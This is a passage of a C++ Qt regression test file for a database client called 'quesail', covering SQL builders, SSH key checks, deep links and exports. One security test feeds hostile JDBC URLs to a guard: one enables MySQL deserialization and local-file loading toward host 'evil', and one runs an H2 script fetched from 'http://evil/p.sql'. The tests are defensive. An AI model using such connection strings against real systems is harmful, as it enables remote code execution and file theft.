                 QStringLiteral("[id] = CAST('550e8400-e29b-41d4-a716-446655440000' AS UNIQUEIDENTIFIER)"));

        quesail::TableColumn oraCol;
        oraCol.name = QStringLiteral("guid_col");
        oraCol.type = QStringLiteral("RAW(16)");
        QCOMPARE(quesail::formatUuidPrimaryKeyPredicate(oraCol, sample, quesail::DatabaseKind::Oracle),
                 QStringLiteral("\"guid_col\" = HEXTORAW('550E8400E29B41D4A716446655440000')"));
    }

    // Y3 (TablePlus#1593): Deep-link quesail:// URI builder & parser
    {
        quesail::DeepLinkTarget target;
        target.action = QStringLiteral("table");
        target.connection = QStringLiteral("prod-pg");
        target.database = QStringLiteral("shop");
        target.schema = QStringLiteral("public");
        target.table = QStringLiteral("orders");
        target.primaryKey = QStringLiteral("42");

        const QString uri = quesail::buildQuesailDeepLink(target);
        QVERIFY(uri.startsWith(QStringLiteral("quesail://table?")));

        QString err;
        const auto parsed = quesail::parseQuesailDeepLink(uri, &err);
        QVERIFY2(parsed.has_value(), qPrintable(err));
        QCOMPARE(parsed->action, QStringLiteral("table"));
        QCOMPARE(parsed->connection, QStringLiteral("prod-pg"));
        QCOMPARE(parsed->database, QStringLiteral("shop"));
        QCOMPARE(parsed->schema, QStringLiteral("public"));
        QCOMPARE(parsed->table, QStringLiteral("orders"));
        QCOMPARE(parsed->primaryKey, QStringLiteral("42"));
    }

    // Y4 (dbeaver#9414): Smart Home (POS1) indentation-toggle navigation in SqlEditor
    {
        QCOMPARE(SqlEditor::computeSmartHomeColumn(QStringLiteral("    SELECT 1"), 8), 4);
        QCOMPARE(SqlEditor::computeSmartHomeColumn(QStringLiteral("    SELECT 1"), 4), 0);
        QCOMPARE(SqlEditor::computeSmartHomeColumn(QStringLiteral("    SELECT 1"), 0), 4);
        QCOMPARE(SqlEditor::computeSmartHomeColumn(QStringLiteral("   "), 2), 0);

        SqlEditor editor;
        editor.setPlainText(QStringLiteral("    SELECT id FROM users;"));
        auto cursor = editor.textCursor();
        cursor.setPosition(12);
        editor.setTextCursor(cursor);
        editor.moveCursorSmartHome();
        QCOMPARE(editor.textCursor().positionInBlock(), 4);
        editor.moveCursorSmartHome();
        QCOMPARE(editor.textCursor().positionInBlock(), 0);
    }

    // Y5 (pgadmin4#9090): Valid unencrypted OpenSSH private key preflight check
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString keyPath = dir.filePath(QStringLiteral("id_ed25519"));
        {
            QFile f(keyPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQ==\n-----END OPENSSH PRIVATE KEY-----\n");
            f.setPermissions(QFileDevice::ReadOwner | QFileDevice::WriteOwner);
        }
        const auto diag = quesail::diagnoseSshPrivateKeyFile(keyPath, false);
        QCOMPARE(diag.code, quesail::SshKeyDiagnosticCode::Ok);
        QVERIFY(diag.usable);
    }

    // Y6 (dbeaver#38133): Fast multi-column result quick filter expression evaluator
    {
        quesail::QueryResult res;
        res.columns = {QStringLiteral("id"), QStringLiteral("status"), QStringLiteral("amount"), QStringLiteral("note")};
        res.rows = {
            {1, QStringLiteral("paid"), 150.5, QStringLiteral("VIP order")},
            {2, QStringLiteral("cancelled"), 40.0, QVariant()},
            {3, QStringLiteral("paid"), 80.0, QStringLiteral("normal")},
        };
        QCOMPARE(quesail::filterCachedResultQuickSearch(res, QStringLiteral("status:paid amount:>100")),
                 (QVector<int>{0}));
        QCOMPARE(quesail::filterCachedResultQuickSearch(res, QStringLiteral("!cancelled")),
                 (QVector<int>{0, 2}));
        QCOMPARE(quesail::filterCachedResultQuickSearch(res, QStringLiteral("note:null")),
                 (QVector<int>{1}));
    }

    // Y7 (dbeaver#10235): Environment accent color & WorkspaceTabs per-tab accent binding
    {
        const QColor prodRed = quesail::ui::tabAccentColorForEnvironment(quesail::ConnectionEnvironment::Production, false);
        const QColor unspec = quesail::ui::tabAccentColorForEnvironment(quesail::ConnectionEnvironment::Unspecified, false);
        QVERIFY(prodRed.isValid());
        QVERIFY(!unspec.isValid());

        quesail::ui::WorkspaceTabs tabs;
        auto* pane = new QWidget(&tabs);
        const int idx = tabs.insertWorkspace(pane, QIcon(), QStringLiteral("prod_query"));
        tabs.setTabAccentColor(idx, prodRed);
        QCOMPARE(tabs.tabAccentColor(idx), prodRed);
    }

    // Y9 (TablePlus#1324): Data compare Markdown report formatter
    {
        quesail::DataCompareResult diffRes;
        diffRes.columns = {QStringLiteral("id"), QStringLiteral("status")};
        diffRes.keyColumns = {QStringLiteral("id")};
        diffRes.identicalCount = 10;
        diffRes.differentCount = 1;
        quesail::DataRowDiff d;
        d.kind = quesail::DataRowDiffKind::Different;
        d.keyValues = {101};
        d.sourceValues = {101, QStringLiteral("paid")};
        d.targetValues = {101, QStringLiteral("pending")};
        d.changedColumns = {1};
        diffRes.diffs << d;

        const QString md = quesail::formatDataCompareReportMarkdown(diffRes, QStringLiteral("src_db"), QStringLiteral("dst_db"));
        QVERIFY(md.contains(QStringLiteral("字段差异 1 行")));
        QVERIFY(md.contains(QStringLiteral("status: paid -> pending")));
    }

    // Y10: Query history export to SQL & JSON
    {
        quesail::QueryHistoryEntry entry;
        entry.executedAtUtcMs = 1700000000000LL;
        entry.connectionName = QStringLiteral("Analytics");
        entry.driver = quesail::DatabaseKind::PostgreSQL;
        entry.database = QStringLiteral("warehouse");
        entry.status = quesail::QueryHistoryStatus::Succeeded;
        entry.durationMs = 42;
        entry.sql = QStringLiteral("SELECT count(*) FROM events");

        const QString sql = quesail::exportQueryHistorySql({entry});
        QVERIFY(sql.contains(QStringLiteral("-- [2023-11-14T22:13:20Z] Analytics / warehouse (succeeded, 42 ms)")));
        QVERIFY(sql.contains(QStringLiteral("SELECT count(*) FROM events;")));

        const QJsonDocument doc = QJsonDocument::fromJson(quesail::exportQueryHistoryJson({entry}));
        QVERIFY(doc.isObject());
        QCOMPARE(doc.object().value(QStringLiteral("entries")).toArray().size(), 1);
    }
}

void WorkbenchRegressionTest::testSprintYBugFixesAndRegressions() {
    // Y2 regression (dbeaver#9964): buildSafeRowDeleteSql formats PostgreSQL UUID PK cleanly
    {
        quesail::TableDefinition schema;
        schema.node.kind = QStringLiteral("table");
        schema.node.schema = QStringLiteral("public");
        schema.node.object = QStringLiteral("sessions");
        quesail::TableColumn pkCol;
        pkCol.name = QStringLiteral("session_id");
        pkCol.type = QStringLiteral("uuid");
        pkCol.primaryKey = 1;
        schema.columns << pkCol;

        quesail::DataRowChange change;
        change.state = quesail::DataRowState::Deleted;
        change.original = {QStringLiteral("550E8400-E29B-41D4-A716-446655440000")};

        const QString delSql = quesail::buildSafeRowDeleteSql(quesail::DatabaseKind::PostgreSQL, schema, change, false);
        QVERIFY(delSql.contains(QStringLiteral("\"session_id\" = '550e8400-e29b-41d4-a716-446655440000'::uuid")));
    }

    // Y3 security regression: Reject credentials in quesail:// deep links & foreign schemes
    {
        QString err;
        QVERIFY(!quesail::parseQuesailDeepLink(QStringLiteral("quesail://alice:secret@open?connection=prod"), &err).has_value());
        QVERIFY(!err.isEmpty());
        QVERIFY(!quesail::parseQuesailDeepLink(QStringLiteral("quesail://open?connection=prod&password=123"), &err).has_value());
        QVERIFY(!quesail::parseQuesailDeepLink(QStringLiteral("https://example.com/open?connection=prod"), &err).has_value());
    }

    // Y5 diagnostics regression (pgadmin4#9090): PPK, passphrase-locked PEM, missing & garbage key files
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        QCOMPARE(quesail::diagnoseSshPrivateKeyFile(dir.filePath(QStringLiteral("missing_key"))).code,
                 quesail::SshKeyDiagnosticCode::NotFound);

        const QString ppkPath = dir.filePath(QStringLiteral("putty.ppk"));
        {
            QFile f(ppkPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("PuTTY-User-Key-File-2: ssh-rsa\n");
        }
        const auto ppkDiag = quesail::diagnoseSshPrivateKeyFile(ppkPath);
        QCOMPARE(ppkDiag.code, quesail::SshKeyDiagnosticCode::PuttyPpkUnsupported);
        QVERIFY(!ppkDiag.usable);

        const QString encPath = dir.filePath(QStringLiteral("enc.pem"));
        {
            QFile f(encPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("-----BEGIN ENCRYPTED PRIVATE KEY-----\nMII...\n-----END ENCRYPTED PRIVATE KEY-----\n");
            f.setPermissions(QFileDevice::ReadOwner | QFileDevice::WriteOwner);
        }
        QCOMPARE(quesail::diagnoseSshPrivateKeyFile(encPath, false).code,
                 quesail::SshKeyDiagnosticCode::PassphraseRequired);
        QCOMPARE(quesail::diagnoseSshPrivateKeyFile(encPath, true).code,
                 quesail::SshKeyDiagnosticCode::Ok);
    }

    // Y10 security regression: Exported history SQL & JSON redact credential literals
    {
        quesail::QueryHistoryEntry sensitive;
        sensitive.executedAtUtcMs = 1700000000000LL;
        sensitive.sql = QStringLiteral("ALTER USER bob IDENTIFIED BY 'SuperSecret99!'");
        const QString sql = quesail::exportQueryHistorySql({sensitive});
        const QByteArray json = quesail::exportQueryHistoryJson({sensitive});
        QVERIFY(!sql.contains(QStringLiteral("SuperSecret99!")));
        QVERIFY(!json.contains("SuperSecret99!"));
    }
}

void WorkbenchRegressionTest::testSprintZFeatures() {
    // Z1 (dbeaver#18965 + dbeaver#36487): IANA canonical timezone normalization
    {
        QCOMPARE(quesail::normalizeIanaTimeZone(QStringLiteral("Asia/Calcutta")), QStringLiteral("Asia/Kolkata"));
        QCOMPARE(quesail::normalizeIanaTimeZone(QStringLiteral("europe/kiev")), QStringLiteral("Europe/Kyiv"));
        QCOMPARE(quesail::normalizeIanaTimeZone(QStringLiteral("Etc/UTC")), QStringLiteral("UTC"));
        QCOMPARE(quesail::normalizeIanaTimeZone(QStringLiteral("Asia/Shanghai")), QStringLiteral("Asia/Shanghai"));
    }

    // Z2 (TablePlus#1118): Check Constraints summary & ALTER ADD CHECK SQL extractor
    {
        quesail::ConnectionProfile profile;
        profile.driver = quesail::DatabaseKind::MySQL;
        quesail::TableDefinition tbl;
        tbl.node.object = QStringLiteral("orders");
        quesail::TableObject chkNamed;
        chkNamed.kind = quesail::TableObjectKind::Check;
        chkNamed.name = QStringLiteral("chk_positive_total");
        chkNamed.expression = QStringLiteral("total >= 0");
        chkNamed.enabled = false;
        quesail::TableObject chkAnon;
        chkAnon.kind = quesail::TableObjectKind::Check;
        chkAnon.expression = QStringLiteral("qty > 0");
        tbl.objects << chkNamed << chkAnon;

        const auto checks = quesail::extractCheckConstraintSummaries(profile, tbl);
        QCOMPARE(checks.size(), 2);
        QVERIFY(checks.at(0).alterAddSql.contains(QStringLiteral("ADD CONSTRAINT `chk_positive_total` CHECK (total >= 0) NOT ENFORCED")));
        QVERIFY(checks.at(1).alterAddSql.contains(QStringLiteral("ADD CHECK (qty > 0)")));
    }

    // Z3 (dbeaver#11140): Default composite PK ORDER BY policy
    {
        quesail::TableDefinition schema;
        quesail::TableColumn colTenant;
        colTenant.name = QStringLiteral("tenant_id");
        colTenant.primaryKey = 2;
        quesail::TableColumn colId;
        colId.name = QStringLiteral("id");
        colId.primaryKey = 1;
        quesail::TableColumn colName;
        colName.name = QStringLiteral("name");
        schema.columns << colTenant << colId << colName;

        const auto ascOrder = quesail::defaultPrimaryKeyOrder(schema, quesail::TablePkSortPolicy::Ascending);
        QCOMPARE(ascOrder.size(), 2);
        QCOMPARE(ascOrder.at(0).column, QStringLiteral("id"));
        QVERIFY(!ascOrder.at(0).descending);
        QCOMPARE(ascOrder.at(1).column, QStringLiteral("tenant_id"));
        QVERIFY(!ascOrder.at(1).descending);

        const auto descOrder = quesail::defaultPrimaryKeyOrder(schema, quesail::TablePkSortPolicy::Descending);
        QCOMPARE(descOrder.size(), 2);
        QVERIFY(descOrder.at(0).descending);
        QVERIFY(quesail::defaultPrimaryKeyOrder(schema, quesail::TablePkSortPolicy::None).isEmpty());
    }

    // Z4 (TablePlus#338 + Sequel-Ace#1693): Auto-refresh presets & safe clamp
    {
        const auto presets = quesail::autoRefreshIntervalPresets();
        QVERIFY(presets.size() >= 5);
        QCOMPARE(presets.first().intervalMs, 0);
        QCOMPARE(quesail::clampAutoRefreshIntervalMs(0), 0);
        QCOMPARE(quesail::clampAutoRefreshIntervalMs(100), 1000);
        QCOMPARE(quesail::clampAutoRefreshIntervalMs(5000), 5000);
        QCOMPARE(quesail::clampAutoRefreshIntervalMs(99999999), 3600000);
    }

    // Z5 (dbeaver#4738): Headless SQL file preflight summary
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString roPath = dir.filePath(QStringLiteral("report.sql"));
        {
            QFile f(roPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("SELECT 1;\nSHOW TABLES;\nSELECT * FROM orders;\n");
        }
        const auto roSummary = quesail::inspectSqlFilePreflight(roPath, quesail::DatabaseKind::MySQL, 2);
        QVERIFY2(roSummary.error.isEmpty(), qPrintable(roSummary.error));
        QCOMPARE(roSummary.statementCount, 3);
        QVERIFY(!roSummary.hasWriteOrDdl);
        QVERIFY(!roSummary.hasClientDirectives);
        QCOMPARE(roSummary.previewStatements.size(), 2);

        const QString ddlPath = dir.filePath(QStringLiteral("migrate.sql"));
        {
            QFile f(ddlPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("SELECT 1;\nDROP TABLE old_logs;\n");
        }
        const auto ddlSummary = quesail::inspectSqlFilePreflight(ddlPath, quesail::DatabaseKind::MySQL);
        QCOMPARE(ddlSummary.statementCount, 2);
        QVERIFY(ddlSummary.hasWriteOrDdl);
    }

    // Z6 (ardm#1165): Redis Cluster INFO keyspace aggregator
    {
        const QString node1 = QStringLiteral("# Keyspace\ndb0:keys=100,expires=10,avg_ttl=500\ndb1:keys=20,expires=0\n");
        const QString node2 = QStringLiteral("# Keyspace\ndb0:keys=250,expires=25,avg_ttl=700\n");
        const auto cluster = quesail::aggregateRedisClusterKeyCounts({node1, node2});
        QCOMPARE(cluster.nodeCount, 2);
        QCOMPARE(cluster.totalKeys, qint64(370));
        QCOMPARE(cluster.totalExpires, qint64(35));
        QCOMPARE(cluster.databases.size(), 2);
        QCOMPARE(cluster.databases.at(0).keys, qint64(350));
    }

    // Z7 (TablePlus#193): Team Sync diff summary Markdown report
    {
        QVector<quesail::TeamDiffItem> diffs;
        diffs.push_back({QStringLiteral("connection"), QStringLiteral("c1"), QStringLiteral("Prod PG"),
                         quesail::TeamDiffKind::Modified, QStringLiteral("host=old"), QStringLiteral("host=new")});
        diffs.push_back({QStringLiteral("snippet"), QStringLiteral("s1"), QStringLiteral("Top Queries"),
                         quesail::TeamDiffKind::OnlyRemote, {}, QStringLiteral("SELECT *")});
        const QString md = quesail::formatTeamDiffSummaryMarkdown(diffs);
        QVERIFY(md.contains(QStringLiteral("仅远端 1 项")));
        QVERIFY(md.contains(QStringLiteral("冲突变更 1 项")));
        QVERIFY(md.contains(QStringLiteral("Prod PG")));
        QVERIFY(md.contains(QStringLiteral("Top Queries")));
    }

    // Z8 (dbeaver#6064 + Sequel-Ace#1227): Multi-line batch transforms
    {
        const QString raw = QStringLiteral("alice\nbob\nalice\n  \ncharlie's");
        const QString quoted = SqlEditor::transformSelectedLines(
            QStringLiteral("a\nO'Brien\n\n"), SqlEditor::LineTransformMode::QuoteSingle);
        QCOMPARE(quoted, QStringLiteral("'a'\n'O''Brien'\n\n"));

        const QString noEmpty = SqlEditor::transformSelectedLines(raw, SqlEditor::LineTransformMode::RemoveEmptyLines);
        const QString dedup = SqlEditor::transformSelectedLines(noEmpty, SqlEditor::LineTransformMode::DeduplicateLines);
        QCOMPARE(dedup, QStringLiteral("alice\nbob\ncharlie's"));

        const QString sorted = SqlEditor::transformSelectedLines(
            QStringLiteral("zeta\nAlpha\nbeta"), SqlEditor::LineTransformMode::SortAscending);
        QCOMPARE(sorted, QStringLiteral("Alpha\nbeta\nzeta"));
    }
}

void WorkbenchRegressionTest::testSprintZBugFixesAndRegressions() {
    // Z5 regression: Client directives detection & missing file handling
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString psqlPath = dir.filePath(QStringLiteral("client.sql"));
        {
            QFile f(psqlPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("\\i schema.sql\nSELECT 1;\n");
        }
        const auto s = quesail::inspectSqlFilePreflight(psqlPath, quesail::DatabaseKind::PostgreSQL);
        QVERIFY(s.hasClientDirectives);
        QVERIFY(s.hasWriteOrDdl);

        const auto missing = quesail::inspectSqlFilePreflight(dir.filePath(QStringLiteral("missing.sql")),
                                                               quesail::DatabaseKind::SQLite);
        QVERIFY(!missing.error.isEmpty());
    }

    // Z9 regression (Sequel-Ace#1806 + dbeaver#7693): Session context drift detection
    {
        const auto pgDrift = quesail::detectSessionContextDrift(
            {QStringLiteral("app"), QStringLiteral("public")},
            {QStringLiteral("app"), QStringLiteral("audit")},
            quesail::DatabaseKind::PostgreSQL);
        QVERIFY(pgDrift.hasDrift());
        QVERIFY(!pgDrift.databaseChanged);
        QVERIFY(pgDrift.schemaChanged);
        QVERIFY(pgDrift.summary.contains(QStringLiteral("audit")));

        const auto mysqlCaseSame = quesail::detectSessionContextDrift(
            {QStringLiteral("ShopDB"), {}},
            {QStringLiteral("shopdb"), {}},
            quesail::DatabaseKind::MySQL);
        QVERIFY(!mysqlCaseSame.hasDrift());

        const auto pgCaseDiff = quesail::detectSessionContextDrift(
            {QStringLiteral("ShopDB"), {}},
            {QStringLiteral("shopdb"), {}},
            quesail::DatabaseKind::PostgreSQL);
        QVERIFY(pgCaseDiff.hasDrift());
    }

    // Z10 security regression (Chat2DB#370 + ardm#294): JDBC gadget URL guard & TLS SNI validation
    {
        QStringList findings;
        QVERIFY(!quesail::inspectJdbcUrlSecurity(
            QStringLiteral("jdbc:mysql://evil:3306/db?autoDeserialize=true&allowLoadLocalInfile=true"), &findings));
        QCOMPARE(findings.size(), 2);

        QVERIFY(!quesail::inspectJdbcUrlSecurity(
            QStringLiteral("jdbc:h2:mem:test;INIT%3DRUNSCRIPT%20FROM%20'http://evil/p.sql'"), &findings));
        QVERIFY(findings.contains(QStringLiteral("INIT=RUNSCRIPT")));

        QVERIFY(quesail::inspectJdbcUrlSecurity(
            QStringLiteral("jdbc:postgresql://db.internal:5432/app?sslmode=verify-full"), &findings));
        QVERIFY(findings.isEmpty());

        QCOMPARE(quesail::effectiveTlsSniHost(QStringLiteral("127.0.0.1")), QString());
        QCOMPARE(quesail::effectiveTlsSniHost(QStringLiteral("[::1]")), QString());
        QCOMPARE(quesail::effectiveTlsSniHost(QStringLiteral("redis.internal")), QStringLiteral("redis.internal"));
        QCOMPARE(quesail::effectiveTlsSniHost(QStringLiteral("10.0.0.8"), QStringLiteral("tls.redis.example")),
                 QStringLiteral("tls.redis.example"));
    }
}

void WorkbenchRegressionTest::testSprintAAFeatures() {
    // AA1 (primary-mirror#17001): Oracle comment DDL & CHAR/BYTE character type formatter
    {
        quesail::ConnectionProfile oraProfile;
        oraProfile.driver = quesail::DatabaseKind::Oracle;
        quesail::CatalogNode node;
        node.schema = QStringLiteral("APP");
        node.object = QStringLiteral("ORDERS");
        QCOMPARE(quesail::oracleCommentDdl(oraProfile, node, QStringLiteral("remark"), QStringLiteral("O'Brien note")),
                 QStringLiteral("COMMENT ON COLUMN \"APP\".\"ORDERS\".\"remark\" IS 'O''Brien note'"));
        QCOMPARE(quesail::formatOracleCharacterType(QStringLiteral("VARCHAR2"), 64, QStringLiteral("C")),
                 QStringLiteral("VARCHAR2(64 CHAR)"));
        QCOMPARE(quesail::formatOracleCharacterType(QStringLiteral("VARCHAR2"), 32, QStringLiteral("B")),
                 QStringLiteral("VARCHAR2(32 BYTE)"));
    }

    // AA2 (primary-mirror#16978): Deduplicated ORDER BY sort-term normalizer
    {
        const QVector<quesail::DataSortTerm> raw{
            {QStringLiteral("id"), false},
            {QStringLiteral("created_at"), false},
            {QStringLiteral("ID"), true}
        };
        const auto norm = quesail::normalizeDataSortTerms(raw);
        QCOMPARE(norm.size(), 2);
        QCOMPARE(norm.at(0).column, QStringLiteral("id"));
        QVERIFY(norm.at(0).descending);
        QCOMPARE(norm.at(1).column, QStringLiteral("created_at"));
    }

    // AA3 (primary-mirror#16928): Rqlite HTTP/HTTPS endpoint URL normalizer
    {
        quesail::ConnectionProfile p;
        p.driver = quesail::DatabaseKind::Rqlite;
        p.host = QStringLiteral("rqlite.corp");
        p.port = 4443;
        p.tls = true;
        QCOMPARE(quesail::buildRqliteEndpointUrl(p, QByteArrayLiteral("/db/query")),
                 QStringLiteral("https://rqlite.corp:4443/db/query"));

        quesail::ConnectionProfile bare;
        bare.driver = quesail::DatabaseKind::Rqlite;
        bare.host = QStringLiteral("127.0.0.1");
        bare.port = 0;
        bare.tls = false;
        QCOMPARE(quesail::buildRqliteEndpointUrl(bare, QByteArrayLiteral("db/execute")),
                 QStringLiteral("http://127.0.0.1:4001/db/execute"));
    }

    // AA4 (primary-mirror#16840): SQLite LocalStore WAL checkpoint & size health check
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString dbPath = dir.filePath(QStringLiteral("workspace.sqlite"));
        quesail::LocalStore store(dbPath);
        store.putDocument(QStringLiteral("k1"), QByteArrayLiteral("{\"ok\":true}"));
        qint64 walAfter = -1;
        QVERIFY(store.checkpointWal(&walAfter));
        QCOMPARE(walAfter, qint64(0));
        const auto health = quesail::checkSqliteWalHealth(dbPath, 1024);
        QVERIFY(health.dbBytes > 0);
        QVERIFY(!health.exceedsThreshold);
    }

    // AA5 (primary-mirror#16645): Cross-version Schema Compare DDL compatibility adapter
    {
        const QString mysql8Ddl = QStringLiteral(
            "CREATE TABLE t (id BIGINT, secret INT INVISIBLE, CONSTRAINT chk CHECK (id > 0) NOT ENFORCED) COLLATE=utf8mb4_0900_ai_ci;");
        QStringList notes;
        const QString downgraded = quesail::adaptDdlForTargetVersion(
            mysql8Ddl, quesail::DatabaseKind::MySQL, quesail::DatabaseVersion::MySQL5_7, &notes);
        QVERIFY(downgraded.contains(QStringLiteral("utf8mb4_general_ci")));
        QVERIFY(!downgraded.contains(QStringLiteral("INVISIBLE")));
        QVERIFY(!downgraded.contains(QStringLiteral("NOT ENFORCED")));
        QCOMPARE(notes.size(), 3);
    }

    // AA6 (primary-mirror#16795): Streaming qint64 SQL file statement/line scanner
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString path = dir.filePath(QStringLiteral("dump.sql"));
        {
            QFile f(path);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("-- comment ; ignored\nINSERT INTO t VALUES ('a;b');\n/* block ; comment */\nSELECT 1;\n");
        }
        const auto stats = quesail::scanSqlFileStats(path);
        QVERIFY2(stats.error.isEmpty(), qPrintable(stats.error));
        QCOMPARE(stats.lineCount, qint64(4));
        QCOMPARE(stats.statementCount, qint64(2));
        QVERIFY(stats.totalBytes > 40);
    }

    // AA7 (dbeaver#18393): DuckDB Parquet export SQL builder
    {
        const QString copySql = quesail::buildDuckDbCopyToParquetSql(
            QStringLiteral("SELECT * FROM events;"),
            QStringLiteral("/tmp/out's.parquet"),
            quesail::ParquetCompression::Zstd);
        QCOMPARE(copySql, QStringLiteral("COPY (SELECT * FROM events) TO '/tmp/out''s.parquet' (FORMAT PARQUET, COMPRESSION ZSTD)"));
    }

    // AA8 (TablePlus#2921): GCP ADC non-secret credentials discovery
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString adcPath = dir.filePath(QStringLiteral("application_default_credentials.json"));
        {
            QFile f(adcPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write(QByteArrayLiteral(
                "{\"type\":\"authorized_user\",\"quota_project_id\":\"analytics-prod\","
                "\"client_secret\":\"must-not-expose\",\"refresh_token\":\"1//secret\"}"));
        }
        const auto adc = quesail::discoverGcpAdcCredentials(adcPath);
        QVERIFY2(adc.found, qPrintable(adc.error));
        QCOMPARE(adc.credentialType, QStringLiteral("authorized_user"));
        QCOMPARE(adc.projectId, QStringLiteral("analytics-prod"));
    }

    // AA9 (TablePlus#607): Table column reordering & MySQL MODIFY COLUMN AFTER / FIRST
    {
        quesail::ConnectionProfile mysqlProfile;
        mysqlProfile.driver = quesail::DatabaseKind::MySQL;
        quesail::TableDefinition tbl;
        tbl.node.object = QStringLiteral("users");
        quesail::TableColumn c1, c2, c3;
        c1.name = QStringLiteral("id"); c1.type = QStringLiteral("BIGINT"); c1.nullable = false;
        c2.name = QStringLiteral("email"); c2.type = QStringLiteral("VARCHAR(128)"); c2.nullable = true;
        c3.name = QStringLiteral("name"); c3.type = QStringLiteral("VARCHAR(64)"); c3.nullable = false;
        tbl.columns << c1 << c2 << c3;

        const auto moveFirst = quesail::buildColumnReorderSql(mysqlProfile, tbl, 2, 0);
        QVERIFY(moveFirst.supportedInPlace);
        QVERIFY(moveFirst.sql.contains(QStringLiteral("MODIFY COLUMN `name` VARCHAR(64) NOT NULL FIRST")));

        const auto moveAfter = quesail::buildColumnReorderSql(mysqlProfile, tbl, 2, 1);
        QVERIFY(moveAfter.supportedInPlace);
        QVERIFY(moveAfter.sql.contains(QStringLiteral("MODIFY COLUMN `name` VARCHAR(64) NOT NULL AFTER `id`")));

        QVERIFY(quesail::reorderTableColumns(tbl, 2, 1));
        QCOMPARE(tbl.columns.at(1).name, QStringLiteral("name"));
    }

    // AA10 (primary-mirror#17006): OpenGauss/PostgreSQL sequence create & setval sync DDL
    {
        quesail::SequenceSyncSpec spec;
        spec.schema = QStringLiteral("public");
        spec.name = QStringLiteral("orders_id_seq");
        spec.incrementBy = 1;
        spec.startValue = 1;
        spec.cacheSize = 20;
        spec.lastValue = 4200;
        spec.isCalled = true;

        const QStringList stmts = quesail::buildSequenceCreateOrSyncSql(quesail::DatabaseKind::OpenGauss, spec);
        QCOMPARE(stmts.size(), 2);
        QVERIFY(stmts.at(0).contains(QStringLiteral("CREATE SEQUENCE IF NOT EXISTS \"public\".\"orders_id_seq\"")));
        QVERIFY(stmts.at(1).contains(QStringLiteral("SELECT setval('\"public\".\"orders_id_seq\"', 4200, true);")));
    }
}

void WorkbenchRegressionTest::testSprintAABugFixesAndRegressions() {
    // AA1 regression (primary-mirror#17001): Clearing Oracle comment uses IS '', never IS NULL (ORA-01780)
    {
        quesail::ConnectionProfile ora;
        ora.driver = quesail::DatabaseKind::Oracle;
        quesail::CatalogNode node;
        node.object = QStringLiteral("EMP");
        const QString clearCol = quesail::oracleCommentDdl(ora, node, QStringLiteral("NOTE"), QString());
        QVERIFY(clearCol.endsWith(QStringLiteral("IS ''")));
        QVERIFY(!clearCol.contains(QStringLiteral("IS NULL")));
    }

    // AA5 regression (primary-mirror#16645): PG12 strips CREATE OR REPLACE TRIGGER & MySQL 8 stays unchanged
    {
        const QString pgTrig = QStringLiteral("CREATE OR REPLACE TRIGGER trg_u AFTER UPDATE ON t FOR EACH ROW EXECUTE FUNCTION f();");
        const QString adapted = quesail::adaptDdlForTargetVersion(
            pgTrig, quesail::DatabaseKind::PostgreSQL, quesail::DatabaseVersion::PostgreSQL12);
        QVERIFY(adapted.startsWith(QStringLiteral("CREATE TRIGGER trg_u")));
        QCOMPARE(quesail::adaptDdlForTargetVersion(pgTrig, quesail::DatabaseKind::PostgreSQL, quesail::DatabaseVersion::PostgreSQL16),
                 pgTrig);
    }

    // AA6 & AA9 & AA10 regressions: Cancelled SQL scan, non-MySQL rebuild notice, invalid seq spec
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString p = dir.filePath(QStringLiteral("cancel.sql"));
        {
            QFile f(p);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("SELECT 1;");
        }
        auto cancel = quesail::cancellation();
        cancel->store(true);
        const auto cancelled = quesail::scanSqlFileStats(p, cancel);
        QVERIFY(cancelled.cancelled);

        quesail::ConnectionProfile pgProfile;
        pgProfile.driver = quesail::DatabaseKind::PostgreSQL;
        quesail::TableDefinition tbl;
        tbl.node.object = QStringLiteral("users");
        tbl.columns << quesail::TableColumn{{}, QStringLiteral("a"), QStringLiteral("int")}
                    << quesail::TableColumn{{}, QStringLiteral("b"), QStringLiteral("int")};
        const auto plan = quesail::buildColumnReorderSql(pgProfile, tbl, 1, 0);
        QVERIFY(!plan.supportedInPlace);
        QVERIFY(plan.requiresTableRebuild);

        quesail::SequenceSyncSpec invalidSeq;
        invalidSeq.name = QStringLiteral("bad_seq");
        invalidSeq.incrementBy = 0;
        QVERIFY(quesail::buildSequenceCreateOrSyncSql(quesail::DatabaseKind::OpenGauss, invalidSeq).isEmpty());
    }
}

void WorkbenchRegressionTest::testSprintABFeatures() {
    // AB1 (primary-mirror#16982 + #16702): Oracle DDL display toggles & Oracle 11g view source fallback SQL
    {
        const QString rawDdl = QStringLiteral(
            "CREATE TABLE \"APP\".\"ORDERS\" (\n"
            "  \"ID\" NUMBER NOT NULL\n"
            ") SEGMENT CREATION IMMEDIATE PCTFREE 10 LOGGING STORAGE(INITIAL 65536 NEXT 1048576) TABLESPACE \"USERS\";");
        quesail::OracleDdlDisplayOptions opts;
        opts.includeStorage = false;
        opts.includeTablespace = false;
        opts.includeSegmentAttributes = false;
        opts.includeSchemaPrefix = false;
        const QString compact = quesail::formatOracleDdlForDisplay(rawDdl, opts);
        QVERIFY(compact.contains(QStringLiteral("CREATE TABLE \"ORDERS\"")));
        QVERIFY(!compact.contains(QStringLiteral("STORAGE(")));
        QVERIFY(!compact.contains(QStringLiteral("TABLESPACE")));
        QVERIFY(!compact.contains(QStringLiteral("PCTFREE")));

        QCOMPARE(quesail::oracleViewSourceFallbackSql(QStringLiteral("hr"), QStringLiteral("emp_v")),
